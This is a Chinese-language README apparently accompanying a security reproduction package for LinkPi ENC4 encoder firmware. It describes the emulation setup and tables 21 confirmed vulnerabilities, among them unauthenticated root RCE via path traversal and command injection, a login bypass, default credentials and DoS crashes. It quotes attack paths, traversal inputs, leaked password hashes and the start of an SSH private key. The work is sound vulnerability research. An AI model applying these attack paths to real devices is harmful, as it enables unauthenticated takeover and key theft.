# LinkPi ENC4 (HI3531DV200) 20260930 漏洞复现交付

本目录是 LinkPi ENC4 固件 build 20260930 的 **HI3531DV200** 机型版本（ENC4 另有 SS528V100 版本，不在本次范围）的漏洞复现交付：
- 固件 → Docker 镜像 `linkpi-enc4:20260930`（MANIFEST 里为脱敏 tag）
- 共 21 条 `VULN-*`，全部 PASS；同厂商 ENC1 机型的对应条目已在本机型逐条做迁移核验
- 新挖掘 1 条 ENC4/HI3531DV200 平台差异产生的新条目 `VULN-jsonrpc-null-deref-netmanager-dos`（PASS，CVSS 7.5）
- 本轮补齐 2 条缺失条目（跨机型对齐，实测 PASS）：`VULN-relay-devmode-nginxconf-rce`、`VULN-relay-renamestorage-oldname-traversal`
- 不包含 CVE-2026-155911 / CVE-2026-155912（任务要求本轮不复现那两条）

## 复现环境

- **固件**：`rootfs-enc4-20260930.zip`
  - 来源：`http://help.linkpi.cn:5735/upgrade/HI3531DV200/rootfs/rootfs-enc4-20260930.zip`
    （HTTP 200，Content-Length 125,631,032 字节，下载后大小一致）
  - zip sha256：`6f6cc6eaaab4433c940123fa163f5dbd9e4b950f8c53375d0d5647a9bb530920`
  - 包内（`unzip -l`）除 `rootfs.ext4` 外还有 `kernel`（sha256
    `d15a6fb639e36fc4c69622fb5299696c4921018b6a23d13cb522bf79112d2ba3`）、`u-boot.bin`
    （sha256 `73afe170359998292de3f46348e4ddff92a615c189a71190ad618927f3b28dd5`）、
    `config`、`lcd.bin`、`logo.bin`、`logo.jpg`、`oled_update.bin`、`update.bin`、`update.jpg`
  - `rootfs.ext4`：321,600,384 字节，**Android sparse image v1.0**（magic `0xED26FF3A`），
    sha256 `1a22f33b468f9a899e0994ec95dc1ac4293af7dfaaac36bc81664337cd8ef96d`
  - 解 sparse：纯 Python 流式转换（`tools/sparse2raw.py`）→ raw ext4 1,048,576,000 字节
    sha256 `da6388fabe1755bf89d4ff5ad96570cb7a2b3d96d97997f2efcf8278a15bdcc5`
  - 抽文件：`debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4；本机无 root，不依赖挂载）
  - 架构：**aarch64**（`/lib` 下 glibc 2.29；`/link/bin/NetManager` 等为 ARM aarch64 ELF），
    在 linux/arm64 容器里可原生运行（不需要 qemu；ENC1 的 ARM32 才需要）
  - Web 栈（厂商原样）：nginx 1.22.1（nginx-http-flv-module 1.2.4），php-fpm 8.0.28
    （`-R` root，127.0.0.1:9000），webroot `/link/webflex`，nginx `/config/` alias →
    `/link/config/`，`/RPC`…`/RPC9` 反代到 `127.0.0.1:6001/6002/6003/6004/7010/7020/7030/7040/7050`
- **镜像**：`linkpi-enc4:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:e4e803943288a47cfc74af346fc48ebffe11ad0d9fd267d48686d3cf87d7a462`
    （`docker image inspect` size 125,648,655 字节）
  - `FROM scratch`，根为厂商 rootfs 解出的原样文件（未替换厂商二进制/配置）；
    `docker run -itdP <image>` 契约：仅 EXPOSE 80/tcp，宿主机随机端口，入口/健康检查用
    `/hostbin/busybox`（aarch64 静态）
  - 入口 `/entry.sh`（`/hostbin/busybox sh /entry.sh`）：
    1. 建厂商 `init/filesystem.sh` 会建的运行目录（`/tmp/log /tmp/snap /tmp/hls /var/run
       /var/log /var/empty /var/spool/cron/crontabs /root/usb /usr/nginx/logs /usr/php/run`）；
    2. `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（与 `service.sh` 一致）；
    3. **nginx 执行说明**：厂商 `/usr/nginx/sbin/nginx`（UPX 3.94 加壳）在本机（Apple-silicon
       macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL（rc=132），因此由
       `/qemu-aarch64-static`（qemu-user-static 7.2+dfsg-7+deb12u18+b3，Debian arm64 包内提取）
       运行。入口先把厂商 nginx 改名为 `nginx.vendor`，在 `/usr/nginx/sbin/nginx` 放一个 3 行
       的 shim（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`）——
       这样 PHP 里 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 这类**同架构
       execve**（qemu-user 不拦截同架构 execve）也会继续跑通（`VULN-relay-rtmpconf-execpull-rce`
       依赖它）。厂商 nginx 二进制本身未改；
    4. 起 nginx、轮询端口就绪后 `tail -f /dev/null`。
  - 健康检查 `/healthcheck.sh`（interval 5s，start-period 60s）：`/hostbin/busybox wget -S -O /dev/null
    http://127.0.0.1/login.php` 并要求响应行 `HTTP/1.1 200`（不是只看端口；见 `verify-image.sh` 的
    实测：`/login.php` 200、9,132 字节、title `LinkPi`）。
  - `VULN-relay-devmode-nginxconf-rce` 的容器前置：vendor `mk_nginx_dev.sh` 用 `ps -eo comm | grep -w nginx`
    选 reload 分支，而入口的 nginx 是 `/qemu-aarch64-static` 起的（comm=`qemu-aarch64-st`）。该条运行前用
    `docker exec` 把 `/qemu-aarch64-static` 复制成 `/hostbin/nginx` 并重启同一 vendor nginx
    （`/hostbin/nginx /usr/nginx/sbin/nginx.vendor -p /usr/nginx`，comm 变成 `nginx`），二进制与镜像未改；
    见该条报告 §3/§4。
  - 未启动的服务：vendor `/link/shell/init.sh` / `app.sh` 不在入口里跑（与 ENC1 交付一致）。
    因此：
    - `/link/bin/NetManager` 等 RPC daemon 由 PoC 在容器内按 `init.sh` 的启动方式手工拉起
      （`docker exec -d … /link/bin/NetManager`）；
    - 依赖 `app.sh` / `gpio.sh` / `update.sh` 的条目（rtty/onvif/gpio/update），PoC 在写入
      配置后由容器内 `docker exec`（或等待 watcher）执行对应脚本，等价于设备上对应脚本被
      启动/重载时执行；
    - `Encoder` 在容器内起不来（SiHisilicon MPP `HI_UNF_CIPHER_Init failed 0x804d0005 →
      init error`）；`Monitor` 在该机型 rootfs 里**不存在**（`app.sh mk_mon_monitor()` 对
      `chip=HI3531DV200` 跳过）；`Scriptor` 属开发者模式（`developer.json enable=false` 默认关）。
- **与真实设备的差异**（如实记录）：
  1. 内核/驱动/视频采集/MPP 未启动，只跑用户态 Web 栈 + 需要时手工拉起的 vendor daemon；
  2. 设备硬编码局域网地址/DHCP 行为未复刻，通过 Docker 发布端口访问；
  3. 容器内所有请求来源是 Docker 转发后的非回环地址（PoC 以 PHP 侧 `REMOTE_ADDR`/容器内
     `/proc/net/tcp` 作为来源证据）；
  4. 本机没有 `/proc`（macOS 宿主）：`capture-pcap.sh stop` 的 dumpcap 存活判断不起作用，
     为了让 dumpcap 在归档前把最后一批包刷盘，三条依赖最后一步读回的 PoC 在 `finish()` 前
     加了 1.5 s 的 flush 等待（代码里有注释说明）；
  5. 宿主 macOS 无 GNU `timeout`（kit 脚本的 preflight 因此会把 `core-tools` 标 FAIL）——
     已把 `timeout` 的本地副本放在 `PATH` 前面跑 `repro-verify.sh`；preflight 其余 FAIL 为
     宿主级项（os=Darwin、bash 3.2 < 4.4），与本交付物无关。
- **本目录约定**：`poc/`（每条的 PoC）、`evidence/`（每条的 pcap + `SHA256SUMS` + `MAP.tsv`）、
  顶层 `REPORT-VULN-<ID>.md`（每条报告，含「## 关键步骤 HTTP 报文」：原始请求行/头/body
  与抓包逐字节一致，Host 统一占位 `192.168.1.20`，可直接粘进 Burp Repeater），`MANIFEST.json`
  （交付契约，21 条），`README.md`（本文件）。

## 交付范围与结论

- 21 条 `VULN-*`：PASS 21。
- 新条目（本轮挖掘，ENC4 平台差异）：
  - `VULN-jsonrpc-null-deref-netmanager-dos`（PASS）：同一 `libLinkBase` 的 `JsonRPCServer::call`
    未知 object 名空指针崩溃，在 ENC4 上经 nginx `/RPC2` → `127.0.0.1:6002` → `/link/bin/NetManager`
    仍可达（vendor gdb 实测 `call+508`、`x0=0x0`），CVSS 3.1 7.5（未认证 daemon 崩溃 DoS）。
- 本轮补齐条目（跨机型对齐，均实测 PASS）：
  - `VULN-relay-devmode-nginxconf-rce`（PASS）：未认证 `relay.php conf/updateDeveloperConf` →
    `mk_nginx_dev.sh` 以 `current=../../../root/usb/<dir>` 路径穿越读攻击者上传的 `project.json`，
    把 `include .../n/x.conf` 写进 `web.conf` 并 reload → 注入 fastcgi location 执行上传 PHP（root）。
  - `VULN-relay-renamestorage-oldname-traversal`（PASS）：未认证 `relay.php root/renameStorageFile`
    的 `oldName` 未校验（`dir`/`newName` 有守卫），`../../usr/local/etc/ssh_host_rsa_key`
    → `/root/usb/<probe>.key`，经 `/files/` 未认证读回设备 SSH 主机私钥。
- 未包含：`CVE-2026-155911` / `CVE-2026-155912`（本轮不复现；同源条目在
  `/Users/xuan/SEC/chat/linkpi_enc1_20260930/`）。
- 每条结论以 `repro-verify.sh` 为准（MANIFEST 的 `verdict` 由它写入）；交付门禁见
  `delivery-check.sh` / `clean-delivery.sh` 的 `CLEAN_DELIVERY: PASS`。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| VULN-nginx-config-alias-disclosure | PASS | 164 | evidence/VULN-nginx-config-alias-disclosure.pcap | poc/VULN-nginx-config-alias-disclosure.py | REPORT-VULN-nginx-config-alias-disclosure.md | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 59576 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| VULN-default-admin-creds | PASS | 106 | evidence/VULN-default-admin-creds.pcap | poc/VULN-default-admin-creds.py | REPORT-VULN-default-admin-creds.md | admin/admin session -> /dashboard.php 200, /sys.php 200 |
| VULN-uploadres-traversal-rce | PASS | 50 | evidence/VULN-uploadres-traversal-rce.pcap | poc/VULN-uploadres-traversal-rce.py | REPORT-VULN-uploadres-traversal-rce.md | GET /lp_uploadres_probe.php -> 'VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)\n REMOTE=192.168.65.1'; REMOTE_ADDR=192.168.65.1 |
| VULN-uploadconf-tzselect-rce | PASS | 76 | evidence/VULN-uploadconf-tzselect-rce.pcap | poc/VULN-uploadconf-tzselect-rce.py | REPORT-VULN-uploadconf-tzselect-rce.md | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-relay-saveconfigfile-filewrite-rce | PASS | 88 | evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap | poc/VULN-relay-saveconfigfile-filewrite-rce.py | REPORT-VULN-relay-saveconfigfile-filewrite-rce.md | GET /fwprobe_0d3adbb5.php?c=id -> 'FWPROBE_RV-275abe7a22a85511bf9d5cfe_0d3adbb5\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_0d3adbb5.txt -> 'FWPROBE_RV-275abe7a22a85511bf9d5cfe_0d3a' |
| VULN-relay-updaterecordfilesname-traversal-rce | PASS | 102 | evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap | poc/VULN-relay-updaterecordfilesname-traversal-rce.py | REPORT-VULN-relay-updaterecordfilesname-traversal-rce.md | GET /upr_2a553aa5/x.php?c=id -> 'UPREN_RV_b7396d2ff6e91f5fb13d7dfb_2a553aa5\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| VULN-relay-systemcrontab-cmd-injection | PASS | 86 | evidence/VULN-relay-systemcrontab-cmd-injection.pcap | poc/VULN-relay-systemcrontab-cmd-injection.py | REPORT-VULN-relay-systemcrontab-cmd-injection.md | GET /config/cron_eab57f16.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-relay-ctx-cmdinj-multi | PASS | 86 | evidence/VULN-relay-ctx-cmdinj-multi.pcap | poc/VULN-relay-ctx-cmdinj-multi.py | REPORT-VULN-relay-ctx-cmdinj-multi.md | GET /config/net_94cae5f7.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-relay-rtmpconf-execpull-rce | PASS | 110 | evidence/VULN-relay-rtmpconf-execpull-rce.pcap | poc/VULN-relay-rtmpconf-execpull-rce.py | REPORT-VULN-relay-rtmpconf-execpull-rce.md | GET /config/rtmp_5a556cbb.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-lph-login-typejuggling-auth-bypass | PASS | 120 | evidence/VULN-lph-login-typejuggling-auth-bypass.pcap | poc/VULN-lph-login-typejuggling-auth-bypass.py | REPORT-VULN-lph-login-typejuggling-auth-bypass.md | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n    "data": {\n        "enable": false,\n        "server": "ntp1.aliyun.com",\n  '; GET /config/LPHAUTH_RV_b553eb511b3e612b463ab18f_c7a29027.txt -> 'LPHAUTH_RV_b553eb511b3e612b463ab18f_c7a29027 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-monitor-api-auth-bypass-rce | PASS | 90 | evidence/VULN-monitor-api-auth-bypass-rce.pcap | poc/VULN-monitor-api-auth-bypass-rce.py | REPORT-VULN-monitor-api-auth-bypass-rce.md | GET /config/rce.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-flvlive-null-deref-dos | PASS | 98 | evidence/VULN-flvlive-null-deref-dos.pcap | poc/VULN-flvlive-null-deref-dos.py | REPORT-VULN-flvlive-null-deref-dos.md | nginx-http-flv-module flv_live NULL-deref worker crash via GET /flv?port=1935&app=live HTTP/1.0 without Host; no-Host /flv trigger -> 0 bytes (eof=True); held keeper connection dropped (eof); dashboard 302 after trigger (worker respawned); repeat trigger identical (2nd keeper dropped) |
| VULN-flvlive-stream-leak-dos | PASS | 6024 | evidence/VULN-flvlive-stream-leak-dos.pcap | poc/VULN-flvlive-stream-leak-dos.py | REPORT-VULN-flvlive-stream-leak-dos.md | nginx-http-flv-module 1.2.4 /flv leaks one ngx_rtmp_live_stream_t per unique stream name (facb13cd fix absent): unique 200 -> <stream> 1->201; unique 200 -> <stream> 201->401; worker RSS 22528->22704 kB (+176 kB for 400 unique names) |
| VULN-netmanager-rpc-cmd-injection | PASS | 426 | evidence/VULN-netmanager-rpc-cmd-injection.pcap | poc/VULN-netmanager-rpc-cmd-injection.py | REPORT-VULN-netmanager-rpc-cmd-injection.md | GET /config/nm_c77ac4d6.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-appsh-rtty-config-cmd-injection | PASS | 170 | evidence/VULN-appsh-rtty-config-cmd-injection.pcap | poc/VULN-appsh-rtty-config-cmd-injection.py | REPORT-VULN-appsh-rtty-config-cmd-injection.md | GET /config/rtty_d39a267f.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| VULN-appsh-onvif-gw-cmd-injection | PASS | 222 | evidence/VULN-appsh-onvif-gw-cmd-injection.pcap | poc/VULN-appsh-onvif-gw-cmd-injection.py | REPORT-VULN-appsh-onvif-gw-cmd-injection.md | GET /config/onv_1d75bc77.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| VULN-gpiosh-eval-hardware-cmd-injection | PASS | 122 | evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap | poc/VULN-gpiosh-eval-hardware-cmd-injection.py | REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md | GET /config/gpio_4ec42d82.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1 |
| VULN-update-unsigned-tar-runonce-rce | PASS | 140 | evidence/VULN-update-unsigned-tar-runonce-rce.pcap | poc/VULN-update-unsigned-tar-runonce-rce.py | REPORT-VULN-update-unsigned-tar-runonce-rce.md | GET /config/upd_cfb45055.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)\nnonce=RV-'; container-side source 192.168.65.1 |
| VULN-jsonrpc-null-deref-netmanager-dos | PASS | 80 | evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap | poc/VULN-jsonrpc-null-deref-netmanager-dos.py | REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_99760585.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| VULN-relay-renamestorage-oldname-traversal | PASS | 102 | evidence/VULN-relay-renamestorage-oldname-traversal.pcap | poc/VULN-relay-renamestorage-oldname-traversal.py | REPORT-VULN-relay-renamestorage-oldname-traversal.md | GET /files/rn_e01b82f2.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| VULN-relay-devmode-nginxconf-rce | PASS | 172 | evidence/VULN-relay-devmode-nginxconf-rce.pcap | poc/VULN-relay-devmode-nginxconf-rce.py | REPORT-VULN-relay-devmode-nginxconf-rce.md | GET /hook_610fb40f.php -> 'DEVMODE_RV-5a64131d6620c67911797973\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |

总计 21 条：PASS=21 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
